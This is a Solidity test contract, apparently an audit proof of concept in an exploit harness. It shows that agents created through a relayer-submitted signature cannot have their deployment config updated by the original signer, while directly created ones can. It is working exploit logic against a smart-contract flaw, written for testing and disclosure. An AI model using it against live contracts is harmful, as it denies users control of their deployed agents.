// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_293_L14_r1 is ExhibitHarness {
    MockERC721 nft;
    address signer;
    address worker;
    address relayer;
    uint256 pk;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        pk = 0xA11CE;
        signer = vm.addr(pk);
        worker = address(0xCAFE);
        relayer = address(0xBEEF);

        nft.mint(signer, 1);
        nft.mint(signer, 2);
    }

    function _createNormalAndPickup(bytes32 pid, uint256 tokenId) private returns (bytes32 req) {
        vm.prank(signer);
        req = blueprint.createAgentWithNFT(pid, "proposal", address(0), "app.crestal.network", tokenId);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function _createWithSigAndPickup(bytes32 pid, uint256 tokenId) private returns (bytes32 req) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "proposal", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        req = blueprint.createAgentWithSigWithNFT(pid, "proposal", address(0), "app.crestal.network", sig, tokenId);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setup();

        bytes32 pid1 = keccak256("p1");
        bytes32 req1 = _createNormalAndPickup(pid1, 1);
        bytes memory data1 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid1, req1, "updated"
        );
        vm.prank(signer);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "normal update failed");

        bytes32 pid2 = keccak256("p2");
        bytes32 req2 = _createWithSigAndPickup(pid2, 2);
        bytes memory data2 = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid2, req2, "updated"
        );
        vm.prank(signer);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "operation still works");
    }
}
